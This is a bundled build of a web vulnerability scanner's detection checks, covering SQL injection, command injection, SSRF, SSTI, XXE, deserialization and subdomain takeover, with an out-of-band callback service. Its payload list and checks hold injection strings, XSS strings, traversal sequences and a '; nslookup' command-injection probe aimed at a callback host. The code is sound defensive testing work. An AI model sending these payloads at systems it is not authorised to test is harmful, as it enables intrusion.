    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/serialized-data-marker/index.ts
function decodedJavaStream(candidate) {
  try {
    const normalized = candidate.replace(/-/g, "+").replace(/_/g, "/");
    const decoded = atob(normalized.padEnd(Math.ceil(normalized.length / 4) * 4, "="));
    return decoded.length >= 5 && decoded.charCodeAt(0) === 172 && decoded.charCodeAt(1) === 237 && decoded.charCodeAt(2) === 0 && decoded.charCodeAt(3) === 5 && [112, 115, 116, 117, 118, 124, 126].includes(decoded.charCodeAt(4));
  } catch {
    return false;
  }
}
function detectSerializedData(bytes, text, section) {
  const found = [];
  const raw = bytes?.subarray(0, 1e6);
  if (raw && raw.length >= 5 && raw[0] === 172 && raw[1] === 237 && raw[2] === 0 && raw[3] === 5 && [112, 115, 116, 117, 118, 124, 126].includes(raw[4] ?? -1)) {
    found.push({ format: "Java Object Serialization", section, evidence: "AC ED 00 05" });
  }
  if (raw && raw.length >= 2 && raw[0] === 128 && [2, 3, 4, 5].includes(raw[1] ?? -1)) {
    found.push({ format: "Python pickle", section, evidence: `80 ${raw[1]?.toString(16).padStart(2, "0")}` });
  }
  if (raw && raw.length >= 2 && raw[0] === 4 && raw[1] === 8) {
    found.push({ format: "Ruby Marshal", section, evidence: "04 08" });
  }
  const sample = text.slice(0, 1e6);
  let decodedSample = sample;
  if (sample.includes("%")) {
    try {
      decodedSample = decodeURIComponent(sample);
    } catch {
    }
  }
  const javaBase64 = /\brO0AB[A-Za-z0-9+/_-]{8,}={0,2}/g;
  let javaStreamFound = false;
  let candidate;
  let examined = 0;
  while ((candidate = javaBase64.exec(decodedSample)) !== null && examined++ < 32) {
    if (decodedJavaStream(candidate[0])) {
      javaStreamFound = true;
      break;
    }
  }
  if (javaStreamFound) {
    found.push({ format: "Java Object Serialization (Base64)", section, evidence: "rO0AB\u2026" });
  }
  if (/\baced0005(?:70|73|74|75|76|7c|7e)[0-9a-f]*\b/i.test(decodedSample)) {
    found.push({ format: "Java Object Serialization (hex)", section, evidence: "aced0005\u2026" });
  }
  if (/\bO:\d+:"[^"\r\n]{1,100}":\d+:\{/.test(sample)) {
    found.push({ format: "PHP serialized object", section, evidence: "O:<length>:<class>:<properties>" });
  }
  if (/\bAAEAAAD[A-Za-z0-9+/]{12,}={0,2}\b/.test(sample)) {
    found.push({ format: ".NET BinaryFormatter candidate (Base64)", section, evidence: "AAEAAAD\u2026" });
  }
  return found;
}
var serialized_data_marker_default = defineCheck(({ step }) => {
  step("inspect", (state, context) => {
    const { request, response } = context.target;
    const requestBody = request.getBody();
    const responseBody = response?.getBody();
    const candidates = [
      ...detectSerializedData(requestBody?.toRaw(), requestBody?.toText() ?? "", "request body"),
      ...detectSerializedData(responseBody?.toRaw(), responseBody?.toText() ?? "", "response body"),
      ...detectSerializedData(void 0, request.getQuery(), "request query"),
      ...detectSerializedData(void 0, (request.getHeader("Cookie") ?? []).join("; "), "Cookie header"),
      ...detectSerializedData(void 0, (response?.getHeader("Set-Cookie") ?? []).join("; "), "Set-Cookie header")
    ];
    const seen = /* @__PURE__ */ new Set();
    const findings = candidates.filter((marker) => {
      const key = `${marker.format}:${marker.section}`;
      if (seen.has(key)) return false;
      seen.add(key);
      return true;
    }).slice(0, 6).map((marker) => ({
      name: `Serialized data marker: ${marker.format}`,
      description: `A ${marker.format} signature was observed in the ${marker.section}. Signature: \`${marker.evidence}\`. This indicates serialized data, not insecure deserialization. Confirm that attacker-controlled input reaches a deserializer before assessing exploitability.`,
      severity: Severity.INFO,
      correlation: { requestID: request.getId(), locations: [] }
    }));
    return done({ state, findings });
  });
  return {
    metadata: {
      id: "serialized-data-marker",
      name: "Serialized Data Marker",
      description: "Passive signatures for Java, PHP, Python, Ruby and .NET serialized data in HTTP messages; no payload mutation",
      type: "passive",
      tags: [Tags.DESERIALIZATION, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    initState: () => ({})
  };
});

// packages/backend/src/checks/java-deser-watch/index.ts
var RICHFACES = /\/faces\/a4j_[0-9.]+\//i;
var JSF_FIELD = /\b(jsf_tree_64|jsf_state_64|javax\.faces\.ViewState)\b/i;
var JAVA_B64 = /\brO0AB[A-Za-z0-9+/=]{8,}/;
var JAVA_HEX = /\baced0005[0-9a-f]{8,}/i;
var VIEWSTATE_STATEFUL = /name="javax\.faces\.ViewState"[^>]*value="(?!stateless)[^"]+"/i;
var java_deser_watch_default = defineCheck(({ step }) => {
  step("inspect", (state, context) => {
    const { request, response } = context.target;
    const url = request.getUrl();
    const reqBody = request.getBody()?.toText() ?? "";
    const respBody = response?.getBody()?.toText() ?? "";
    const haystack = `${url}
${reqBody}
${respBody}`;
    const findings = [];
    const add = (name, description, severity) => {
      findings.push({
        name,
        description,
        severity,
        correlation: { requestID: request.getId(), locations: [] }
      });
    };
    if (RICHFACES.test(url)) {
      add(
        "RichFaces resource \u2014 possible Java deserialization entry point",
        "The URL matches a RichFaces `/faces/a4j_<version>/` resource. These endpoints historically deserialize attacker-controlled state (CVE-2013-2165 / CVE-2018-14667). **Candidate, not confirmed** \u2014 verify the resource deserializes the `do`/`DATA` parameter.",
        Severity.MEDIUM
      );
    }
    if (JSF_FIELD.test(haystack) || VIEWSTATE_STATEFUL.test(respBody)) {
      add(
        "JSF serialized ViewState observed",
        "A JSF view-state field (`jsf_tree_64`/`jsf_state_64`/`javax.faces.ViewState`) is present. If the state is GZIP/Base64 and not encrypted/MAC'd, it may deserialize attacker input. **Candidate, not confirmed** \u2014 check that state is stateful and lacks integrity protection.",
        Severity.MEDIUM
      );
    }
    if (JAVA_B64.test(haystack) || JAVA_HEX.test(haystack)) {
      add(
        "Java serialized object stream disclosed",
        "A Java serialized stream magic marker (`AC ED 00 05`, base64 `rO0AB`) appears in the request or response. Serialized objects crossing a trust boundary are a deserialization risk. **Candidate, not confirmed** \u2014 confirm the sink deserializes untrusted input.",
        Severity.HIGH
      );
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "java-deser-watch",
      name: "Java Deserialization Watch (RichFaces / JSF / stream)",
      description: "Passively flags Java deserialization entry points: RichFaces resources, JSF view state, and Base64/magic-byte serialized streams",
      type: "passive",
      tags: [Tags.DESERIALIZATION, Tags.RCE, Tags.FRAMEWORK, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.HIGH, Severity.MEDIUM],
      aggressivity: { minRequests: 0, maxRequests: 0 }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/sqli-boolean-blind/index.ts
function buildPairs(baseValue) {
  return [
    {
      truePayload: baseValue + "' AND '1'='1",
      falsePayload: baseValue + "' AND '1'='2",
      flavor: "single-quote string context"
    },
    {
      truePayload: baseValue + " AND 1=1",
      falsePayload: baseValue + " AND 1=2",
      flavor: "numeric context"
    }
  ];
}
function bodyLength(text) {
  return text === void 0 ? -1 : text.length;
}
function pctDiff(a, b) {
  const base = Math.max(a, 1);
  return Math.abs(a - b) / base;
}
var sqli_boolean_blind_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        testParams,
        currentParamIndex: 0
      }
    });
  });
  step("testParam", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    const advance = () => continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        currentParamIndex: state.currentParamIndex + 1
      }
    });
    const baselineSpec = currentParam.inject(currentParam.value);
    const baselineResult = await context.sdk.requests.send(baselineSpec);
    const baselineRepeat = await context.sdk.requests.send(currentParam.inject(currentParam.value));
    const baselineLen = bodyLength(baselineResult.response?.getBody()?.toText());
    const repeatLen = bodyLength(baselineRepeat.response?.getBody()?.toText());
    if (baselineLen <= 0 || repeatLen <= 0 || pctDiff(baselineLen, repeatLen) > 0.02 || baselineResult.response?.getCode() !== baselineRepeat.response?.getCode()) {
      return advance();
    }
    for (const pair of buildPairs(currentParam.value)) {
      const trueResult = await context.sdk.requests.send(
        currentParam.inject(pair.truePayload)
      );
      const falseResult = await context.sdk.requests.send(
        currentParam.inject(pair.falsePayload)
      );
      const trueRepeat = await context.sdk.requests.send(currentParam.inject(pair.truePayload));
      const falseRepeat = await context.sdk.requests.send(currentParam.inject(pair.falsePayload));
      const trueLen = bodyLength(trueResult.response?.getBody()?.toText());
      const falseLen = bodyLength(falseResult.response?.getBody()?.toText());
      const trueRepeatLen = bodyLength(trueRepeat.response?.getBody()?.toText());
      const falseRepeatLen = bodyLength(falseRepeat.response?.getBody()?.toText());
      if (trueLen <= 0 || falseLen <= 0 || trueRepeatLen <= 0 || falseRepeatLen <= 0) {
        continue;
      }
      const trueMatchesBaseline = pctDiff(baselineLen, trueLen) <= 0.05;
      const falseDiffersBaseline = pctDiff(baselineLen, falseLen) > 0.1;
      const falseDiffersTrue = pctDiff(trueLen, falseLen) > 0.1;
      const repeatStable = pctDiff(trueLen, trueRepeatLen) <= 0.02 && pctDiff(falseLen, falseRepeatLen) <= 0.02;
      const statusStable = trueResult.response?.getCode() === baselineResult.response?.getCode() && trueRepeat.response?.getCode() === baselineResult.response?.getCode() && falseResult.response?.getCode() === falseRepeat.response?.getCode();
      if (trueMatchesBaseline && falseDiffersBaseline && falseDiffersTrue && pctDiff(baselineLen, trueRepeatLen) <= 0.05 && pctDiff(baselineLen, falseRepeatLen) > 0.1 && repeatStable && statusStable) {
        return done({
          findings: [
            {
              name: "Reproducible boolean differential in '" + currentParam.name + "'",
              description: `Parameter \`${currentParam.name}\` in ${currentParam.source} showed a repeatable boolean differential (${pair.flavor}). This is a strong SQL injection signal; query control and impact still require manual validation. Original parameter value is omitted from this report.

**TRUE suffix:** \`${pair.truePayload.slice(currentParam.value.length)}\`
**FALSE suffix:** \`${pair.falsePayload.slice(currentParam.value.length)}\`

**Response lengths:** baseline ${baselineLen}/${repeatLen}; TRUE ${trueLen}/${trueRepeatLen}; FALSE ${falseLen}/${falseRepeatLen} bytes.`,
              severity: Severity.HIGH,
              correlation: {
                requestID: trueResult.request.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
    }
    return advance();
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "boolean-blind-sqli",
      name: "Boolean-Based Blind SQL Injection",
      description: "Detects boolean-based blind SQL injection using a TRUE/FALSE differential against a baseline to confirm the finding with high confidence",
      type: "active",
      tags: [Tags.SQLI, Tags.INJECTION],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 6,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().withQueryKeys().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0
    }),
    when: (target) => hasParameters(target)
  };
});

// packages/backend/src/services/oob/types.ts
var defaultOobFetch = async (url, init2) => globalThis.fetch(url, init2);
async function pollEventsSince(provider, config, zone, timestamp, match = () => true) {
  const deadline = Date.now() + Math.max(0, config.pollTimeoutMs);
  while (true) {
    const remaining = Math.max(0, deadline - Date.now());
    let timer;
    const events = await Promise.race([
      provider.eventsSince(zone, timestamp),
      new Promise((resolve) => {
        timer = setTimeout(() => resolve([]), remaining);
      })
    ]).finally(() => {
      if (timer) clearTimeout(timer);
    });
    const matching = events.filter(match);
    if (matching.length > 0 || Date.now() >= deadline) return matching;
    const delay = Math.min(1e3, deadline - Date.now());
    if (delay <= 0) return [];
    await new Promise((resolve) => setTimeout(resolve, delay));
  }
}
function uniqueHost(prefix, testID, zone, nonce = randomHex(6)) {
  const label = `${prefix.toLowerCase().replace(/[^a-z0-9-]/g, "-").replace(/-+/g, "-")}-${nonce}`;
  return `${label}-${testID.toLowerCase().replace(/[^a-z0-9-]/g, "-").replace(/-+/g, "-")}.${zone}`.replace(/\.+/g, ".");
}
function eventTime(value) {
  const iso = value.replace(" ", "T");
  return Date.parse(/(?:Z|[+-]\d\d:?\d\d)$/i.test(iso) ? iso : `${iso}Z`);
}
function parseEvents(value, since) {
  if (typeof value !== "object" || value === null) return [];
  const object = value;
  const list = Array.isArray(object.data) ? object.data : Array.isArray(object.events) ? object.events : [];
  const events = [];
  for (const item of list) {
    if (typeof item !== "object" || item === null) continue;
    const event = item;
    if (event.type !== "dns" || typeof event.hostname !== "string" || typeof event.created_at !== "string") continue;
    const createdAt = eventTime(event.created_at);
    if (!Number.isFinite(createdAt)) continue;
    events.push({ type: "dns", hostname: event.hostname.toLowerCase().replace(/\.$/, ""), createdAt });
  }
  return events.filter((event) => event.createdAt >= since - 5e3);
}
function retryAfterMs(value) {
  if (!value) return 6e4;
  const seconds = Number(value);
  if (Number.isFinite(seconds)) return Math.max(1e3, Math.min(seconds * 1e3, 6e4));
  const date = Date.parse(value);
  return Number.isFinite(date) ? Math.max(1e3, Math.min(date - Date.now(), 6e4)) : 6e4;
}

// packages/backend/src/services/oob/dnshook.ts
var DnshookProvider = class {
  zone;
  config;
  apiKey;
  fetch;
  now;
  sleep;
  createNonce;
  constructor(config, options = {}) {
    this.config = config;
    this.zone = config.zones[0] ?? "";
    Object.defineProperty(this, "apiKey", { value: options.apiKey, enumerable: false });
    this.fetch = options.fetch ?? defaultOobFetch;
    this.now = options.now ?? Date.now;
    this.sleep = options.sleep ?? ((ms) => new Promise((resolve) => setTimeout(resolve, ms)));
    this.createNonce = options.createNonce ?? (() => Math.random().toString(16).slice(2, 8));
  }
  createUniqueHost(prefix, testID) {
    return uniqueHost(prefix, testID, this.config.zones[0] ?? "", this.createNonce());
  }
  async healthCheck(zone) {
    const host = uniqueHost("hc", "control", zone, this.createNonce());
    const since = this.now();
    const response = await this.fetch(`https://cloudflare-dns.com/dns-query?name=${encodeURIComponent(host)}&type=A`, {
      headers: { Accept: "application/dns-json" }
    });
    if (response.status !== 200) return false;
    const events = await this.eventsSince(zone, since);
    return events.some((event) => event.hostname === host);
  }
  async eventsSince(zone, timestamp) {
    const token = zone.toLowerCase().replace(/\.dnshook\.site$/, "");
    if (!/^[a-f0-9-]{36}$/.test(token)) throw new Error("Invalid DNSHook zone");
    const headers = { Accept: "application/json" };
    if (this.apiKey) headers["Api-Key"] = this.apiKey;
    const response = await this.fetch(`https://webhook.site/token/${token}/requests?sorting=newest&per_page=${this.config.maxEvents}`, { headers });
    if (response.status === 429) {
      const delay = retryAfterMs(response.headers.get("Retry-After"));
      await this.sleep(delay);
      return [];
    }
    if (response.status !== 200) return [];
    return parseEvents(await response.json(), timestamp);
  }
};

// packages/backend/src/services/oob/generic-json.ts
var GenericJsonProvider = class {
  zone;
  config;
  fetch;
  sleep;
  createNonce;
  constructor(config, options = {}) {
    const sample = new URL(config.callbackApiUrl.replaceAll("{zone}", "example.org"));
    const local = ["localhost", "127.0.0.1", "[::1]"].includes(sample.hostname);
    if (sample.protocol !== "https:" && !(sample.protocol === "http:" && local)) {
      throw new Error("The callback API must use HTTPS or HTTP on localhost");
    }
    this.config = config;
    this.zone = config.zones[0] ?? "";
    this.fetch = options.fetch ?? defaultOobFetch;
    this.sleep = options.sleep ?? ((ms) => new Promise((resolve) => setTimeout(resolve, ms)));
    this.createNonce = options.createNonce ?? (() => Math.random().toString(16).slice(2, 8));
  }
  createUniqueHost(prefix, testID) {
    return uniqueHost(prefix, testID, this.config.zones[0] ?? "", this.createNonce());
  }
  async healthCheck(zone) {
    const host = uniqueHost("hc", "control", zone, this.createNonce());
    const events = await this.eventsSince(zone, Date.now());
    return events.some((event) => event.hostname === host);
  }
  async eventsSince(zone, timestamp) {
    const response = await this.fetch(this.config.callbackApiUrl.replaceAll("{zone}", encodeURIComponent(zone)), {
      headers: { Accept: "application/json" }
    });
    if (response.status === 429) {
      await this.sleep(retryAfterMs(response.headers.get("Retry-After")));
      return [];
    }
    if (response.status !== 200) return [];
    return parseEvents(await response.json(), timestamp);
  }
};

// packages/backend/src/services/oob/index.ts
var provisioning = /* @__PURE__ */ new WeakMap();
async function provisionDnshookZone(fetch2, apiKey) {
  const headers = { Accept: "application/json", "Content-Type": "application/json" };
  if (apiKey) headers["Api-Key"] = apiKey;
  const response = await fetch2("https://webhook.site/token", {
    method: "POST",
    headers,
    body: JSON.stringify({ default_status: 200, default_content: "", default_content_type: "text/plain", expiry: 604800, request_limit: 1e3, actions: false })
  });
  if (response.status < 200 || response.status >= 300) throw new Error(`Unable to provision DNSHook token: HTTP ${response.status}`);
  const body = await response.json();
  if (typeof body.uuid !== "string" || !/^[a-f0-9-]{36}$/i.test(body.uuid)) throw new Error("DNSHook provisioning returned an invalid token");
  return `${body.uuid.toLowerCase()}.dnshook.site`;
}
function createOobProvider(config, options = {}) {
  if (config.provider === "generic-json") return Promise.resolve(new GenericJsonProvider(config, options));
  const existing = provisioning.get(config);
  if (existing) return existing;
  const pending = (async () => {
    const fetch2 = options.fetch ?? defaultOobFetch;
    const apiKey = options.apiKey;
    const zones = config.zones.length > 0 ? config.zones : [await provisionDnshookZone(fetch2, apiKey)];
    return new DnshookProvider({ ...config, zones }, { ...options, fetch: fetch2, apiKey });
  })();
  provisioning.set(config, pending);
  void pending.catch(() => provisioning.delete(config));
  return pending;
}

// packages/backend/src/checks/_shared/oob-check.ts
function createOobCheck(config, providerFactory = createOobProvider) {
  return defineCheck(({ step }) => {
    step("findParameters", (state, context) => {
      const params = extractParameters2(context);
      if (params.length === 0) return done({ state });
      return continueWith({ nextStep: "healthCheck", state: { ...state, params, currentParamIndex: 0, host: "" } });
    });
    step("healthCheck", async (state, context) => {
      const configMotor = context.config.motor;
      const provider = await providerFactory(configMotor.oob);
      if (!await provider.healthCheck(provider.zone)) return done({ state });
      const host = provider.createUniqueHost(config.id, config.id);
      return continueWith({ nextStep: "sendProbe", state: { ...state, host } });
    });
    step("sendProbe", async (state, context) => {
      const param = state.params[state.currentParamIndex];
      if (!param) return done({ state });
      const provider = await providerFactory(context.config.motor.oob);
      const { request } = await context.sdk.requests.send(param.inject(config.payload(state.host)));
      const events = await pollEventsSince(
        provider,
        context.config.motor.oob,
        provider.zone,
        Date.now() - 5e3,
        (event) => event.hostname === state.host
      );
      if (events.some((event) => event.hostname === state.host)) {
        return done({
          findings: [{
            name: `${config.name} in parameter '${param.name}'`,
            description: `${config.oracle}

Callback host: ${state.host}
Request ID: ${request.getId()}
Negative control: no matching callback is required for a negative result; absence remains inconclusive.`,
            severity: config.severity,
            validationStatus: "validated",
            correlation: { requestID: request.getId(), locations: [] }
          }],
          state
        });
      }
      return continueWith({
        nextStep: "nextParameter",
        state: { ...state, currentParamIndex: state.currentParamIndex + 1 }
      });
    });
    step("nextParameter", (state) => done({ state }));
    return {
      metadata: {
        id: config.id,
        name: config.name,
        description: config.description,
        type: "active",
        tags: config.tags,
        severities: [config.severity],
        aggressivity: { minRequests: 2, maxRequests: 3 },
        requiredCapabilities: ["oob"]
      },
      dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
      initState: () => ({ params: [], currentParamIndex: 0, host: "" }),
      when: (target) => hasParameters(target)
    };
  });
}

// packages/backend/src/payloads/families/injection.ts
var INJECTION_FAMILIES = [
  { id: "sqli-error", baseValues: ["'", '"', "1 OR 1=1", "1 OR 1=2"], risk: "medium", oracle: "Differential SQL error or stable boolean result", negativeControl: "Original value and false condition", maxRequests: 24 },
  { id: "sqli-time", baseValues: ["' OR SLEEP(5)--", "' OR SLEEP(0)--", "'; SELECT pg_sleep(5)--", "'; WAITFOR DELAY '0:0:5'--"], risk: "medium", oracle: "Dose-response delay in repeated requests", negativeControl: "Zero-delay and original baseline", maxRequests: 12 },
  { id: "ssti", baseValues: ["{{1337*1331}}", "${1337*1331}", "<%= 1337*1331 %>", "#{1337*1331}"], risk: "medium", oracle: "Calculated 1779547 without raw template", negativeControl: "Escaped literal expression", maxRequests: 16 },
  { id: "command", baseValues: [";echo MARK", "|echo MARK", "$(echo MARK)", "`echo MARK`"], risk: "high", oracle: "Unique command marker or OOB interaction", negativeControl: "Separator removed and nonexistent command", maxRequests: 16 },
  { id: "xss", baseValues: ["<b>MARK</b>", '"onfocus=alert(1) x="', "<img src=x onerror=alert(1)>", "<svg/onload=alert(1)>"], risk: "medium", oracle: "Inert execution in isolated browser", negativeControl: "Escaped output without execution", maxRequests: 16 },
  { id: "ssrf", baseValues: ["http://OOB/", "http://127.0.0.1/", "http://[::1]/", "http://2130706433/"], risk: "high", oracle: "Unique OOB DNS or HTTP interaction", negativeControl: "Invalid URL and allowlisted public endpoint", maxRequests: 16 },
  { id: "nosql", baseValues: ['{"$ne":null}', "user[$ne]=", '{"$gt":""}', "user[$regex]=^adm"], risk: "medium", oracle: "Stable logical differential", negativeControl: "Unknown operator and false condition", maxRequests: 16 },
  { id: "traversal", baseValues: ["../../../CANARY", "..%2f..%2fCANARY", "....//....//CANARY", "..%c0%afCANARY"], risk: "high", oracle: "Synthetic canary outside the permitted directory in lab", negativeControl: "Public file inside the permitted directory", maxRequests: 12 }
];
var FAMILY_IDS = INJECTION_FAMILIES.map((family) => family.id);

// packages/backend/src/checks/_definitions/core.ts
var payloadFamily = (id) => INJECTION_FAMILIES.find((family) => family.id === id);
function result2(input, name, description, severity, validationStatus) {
  return {
    name,
    description,
    severity,
    validationStatus,
    correlation: { requestID: input.requestID, locations: [] }
  };
}
function authDifferential(input, family) {
  const success = /"(?:authenticated|success|isAdmin|role)"\s*:\s*(?:true|"admin")/i.test(input.body) && !/"(?:authenticated|success|isAdmin|role)"\s*:\s*(?:true|"admin")/i.test(input.baselineBody);
  if (success) {
    return result2(input, `${family} authorization differential in parameter '${input.param.name}'`, `A privileged response appeared only after the probe. Negative control: original value did not produce the privileged response.`, Severity.HIGH, "validated");
  }
  const parserError = /MongoError|CastError|NamingException|XPathException|InvalidClassException|unserialize\(\)|UnpicklingError/i;
  if (parserError.test(input.body) && !parserError.test(input.baselineBody)) {
    return result2(input, `${family} parser signal in parameter '${input.param.name}'`, `A parser-specific error appeared only after the probe. This is a candidate, not validation of exploitation.`, Severity.LOW, "suspected");
  }
  return void 0;
}
var ssrfOobCheck = createSsrfOobCheck();
function createSsrfOobCheck(providerFactory) {
  return createOobCheck({
    id: "ssrf-detection",
    name: "Server-Side Request Forgery (OOB)",
    description: "Confirms SSRF only through a unique OOB interaction",
    tags: [Tags.SSRF],
    severity: Severity.HIGH,
    payload: (host) => `http://${host}/`,
    oracle: "A unique callback host was resolved after the probe, confirming a server-side request."
  }, providerFactory);
}
var xxeDetection = createDifferentialCheck({
  id: "xxe-detection",
  name: "XML External Entity expansion",
  description: "Detects entity expansion with an inert marker before any external entity test",
  tags: [Tags.XXE],
  severities: [Severity.HIGH],
  payloads: [`<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x "\xA7MARK">]><r>&x;</r>`],
  evaluate: (input) => input.body.includes(input.marker) && !input.baselineBody.includes(input.marker) ? result2(input, `XXE entity expansion in parameter '${input.param.name}'`, `The marker was expanded by the XML parser instead of returned literally.`, Severity.HIGH, "validated") : void 0
});
var sqliTimeCheck = createDifferentialCheck({
  id: "time-based-multi-sqli",
  name: "Time-Based Blind SQL Injection",
  description: "Requires dose-response delay above the measured baseline",
  tags: [Tags.SQLI],
  severities: [Severity.HIGH],
  payloads: ["' OR SLEEP(0)--", "' OR SLEEP(5)--", "' OR SLEEP(10)--"],
  family: payloadFamily("sqli-time"),
  evaluate: (input) => !input.payload.includes("SLEEP(0)") && input.timeDelta >= (input.context.config.motor?.timingThresholdMs ?? 4500) ? result2(input, `Time-based blind SQL injection in parameter '${input.param.name}'`, `The response exceeded the baseline by ${input.timeDelta}ms, above the configured threshold.`, Severity.HIGH, "validated") : void 0
});
var commandInjectionAdvanced = createOobCheck({
  id: "command-injection-advanced",
  name: "OS Command Injection (OOB)",
  description: "Confirms command execution through a unique OOB lookup",
  tags: [Tags.COMMAND_EXECUTION, Tags.RCE],
  severity: Severity.CRITICAL,
  payload: (host) => `; nslookup ${host}`,
  oracle: "A unique DNS lookup followed the command separator, confirming command execution."
});
var sstiCheck = createDifferentialCheck({
  id: "ssti-advanced",
  name: "Server-Side Template Injection",
  description: "Distinguishes template evaluation from literal reflection",
  tags: [Tags.SSTI],
  severities: [Severity.HIGH],
  payloads: ["{{1337*1331}}"],
  family: payloadFamily("ssti"),
  evaluate: (input) => input.body.includes("1779547") && !input.body.includes("{{1337*1331}}") && !input.baselineBody.includes("1779547") ? result2(input, `SSTI in parameter '${input.param.name}'`, `The expression was calculated by the server instead of returned literally.`, Severity.HIGH, "validated") : void 0
});
var insecureDeserialization = createDifferentialCheck({
  id: "insecure-deserialization",
  name: "Deserialization parser differential",
  description: "Treats serialization markers and parser errors as candidates until an OOB gadget proves more",
  tags: [Tags.DESERIALIZATION],
  severities: [Severity.LOW, Severity.HIGH],
  payloads: ["AAAA_CORRUPT_SERIALIZED"],
  evaluate: (input) => authDifferential(input, "Deserialization")
});
var nosqlCheck = createDifferentialCheck({
  id: "nosql-injection",
  name: "NoSQL Injection",
  description: "Uses operator and type differentials with a false control",
  tags: [Tags.NOSQL],
  severities: [Severity.LOW, Severity.HIGH],
  payloads: ['{"$ne":null}'],
  family: payloadFamily("nosql"),
  evaluate: (input) => authDifferential(input, "NoSQL")
});
var ldapInjection = createDifferentialCheck({
  id: "ldap-injection",
  name: "LDAP Injection",
  description: "Detects logical LDAP differentials instead of parser errors alone",
  tags: [Tags.LDAP],
  severities: [Severity.LOW, Severity.HIGH],
  payloads: ["' or '1'='1"],
  evaluate: (input) => authDifferential(input, "LDAP")
});
var xpathInjection = createDifferentialCheck({
  id: "xpath-injection",
  name: "XPath Injection",
  description: "Detects logical XPath differentials instead of parser errors alone",
  tags: [Tags.XPATH],
  severities: [Severity.LOW, Severity.HIGH],
  payloads: ["' or '1'='1"],
  evaluate: (input) => authDifferential(input, "XPath")
});
var ssiInjection = createDifferentialCheck({
  id: "ssi-injection",
  name: "Server-Side Includes Injection",
  description: "Requires evaluated SSI marker output instead of payload reflection",
  tags: [Tags.SSI],
  severities: [Severity.HIGH],
  payloads: ['<!--#echo var="\xA7MARK"-->'],
  evaluate: (input) => input.body.includes(input.marker) && !input.body.includes("<!--#echo") && !input.baselineBody.includes(input.marker) ? result2(input, `SSI evaluation in parameter '${input.param.name}'`, `The marker was produced by SSI evaluation rather than literal reflection.`, Severity.HIGH, "validated") : void 0
});
var pathTraversalAdvanced = createDifferentialCheck({
  id: "path-traversal-advanced",
  name: "Path Traversal canary",
  description: "Uses only a synthetic canary to prove path escape in lab",
  tags: [Tags.INPUT_VALIDATION],
  severities: [Severity.HIGH],
  payloads: ["../../../\xA7MARK"],
  family: payloadFamily("traversal"),
  verify: (input) => input.body.includes(input.marker) && !input.baselineBody.includes(input.marker) ? result2(input, `Path traversal canary in parameter '${input.param.name}'`, `A synthetic canary outside the intended directory was returned. No target file is read by this check.`, Severity.HIGH, "validated") : void 0
});
var failOpenCheck = createDifferentialCheck({
  id: "fail-open",
  name: "Exceptional Conditions and Fail-open",
  description: "Detects authorization changes caused by duplicate keys or malformed input",
  tags: [Tags.ERROR_HANDLING],
  severities: [Severity.HIGH],
  payloads: ['{"role":"user","role":"admin"}'],
  evaluate: (input) => authDifferential(input, "Fail-open")
});

// packages/backend/src/checks/subdomain-takeover-dns/index.ts
var FINGERPRINTS = [
  { provider: "GitHub Pages", any: ["There isn't a GitHub Pages site here"] },
  { provider: "AWS S3", all: ["NoSuchBucket", "s3"] },
  { provider: "AWS S3", any: ["The specified bucket does not exist"] },
  {
    provider: "Heroku",
    any: ["No Such App", "herokucdn.com/error-pages/no-such-app.html"]
  },
  { provider: "Fastly", any: ["Fastly error: unknown domain"] },
  {
    provider: "CloudFront",
    all: ["The request could not be satisfied", "CloudFront"]
  },
  { provider: "Shopify", any: ["Sorry, this shop is currently unavailable"] },
  { provider: "Bitbucket / GitHub", any: ["Repository not found"] },
  { provider: "Surge.sh", all: ["project not found", "surge.sh"] },
  { provider: "WordPress", all: ["Do you want to register", "wordpress.com"] },
  {
    provider: "YouTrack",
    any: ["is not a registered InCloud YouTrack"]
  },
  {
    provider: "UserVoice",
    any: ["This UserVoice subdomain is currently available"]
  },
  { provider: "Vercel", all: ["Unrecognized domain", "now.sh"] },
  { provider: "Vercel", all: ["Unrecognized domain", "Vercel"] },
  { provider: "Tumblr / Feedpress", any: ["The feed has not been found."] }
];
var subdomain_takeover_dns_default = defineCheck(({ step }) => {
  step("matchFingerprints", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const body = response.getBody()?.toText();
    if (body === void 0 || body.length === 0) {
      return done({ state });
    }
    const status = response.getCode();
    const likelyTakeoverContext = status >= 400 || body.length < 2e3;
    const findings = [];
    const seenProviders = /* @__PURE__ */ new Set();
    for (const fp of FINGERPRINTS) {
      if (seenProviders.has(fp.provider)) {
        continue;
      }
      const allMatch = fp.all !== void 0 && fp.all.every((s) => body.includes(s));
      const anyMatch = fp.any !== void 0 && fp.any.some((s) => body.includes(s));
      if (allMatch || anyMatch) {
        if (!likelyTakeoverContext) {
          continue;
        }
        seenProviders.add(fp.provider);
        findings.push({
          name: `Potential Subdomain Takeover (${fp.provider})`,
          description: `The response contains a fingerprint associated with an unclaimed **${fp.provider}** resource. If this host points (via CNAME/DNS) to a de-provisioned ${fp.provider} resource, an attacker may be able to claim it and serve content from this domain.

**Provider:** ${fp.provider}
**Response status:** ${status}

Verify the DNS record and confirm whether the referenced resource is unclaimed.`,
          severity: Severity.HIGH,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
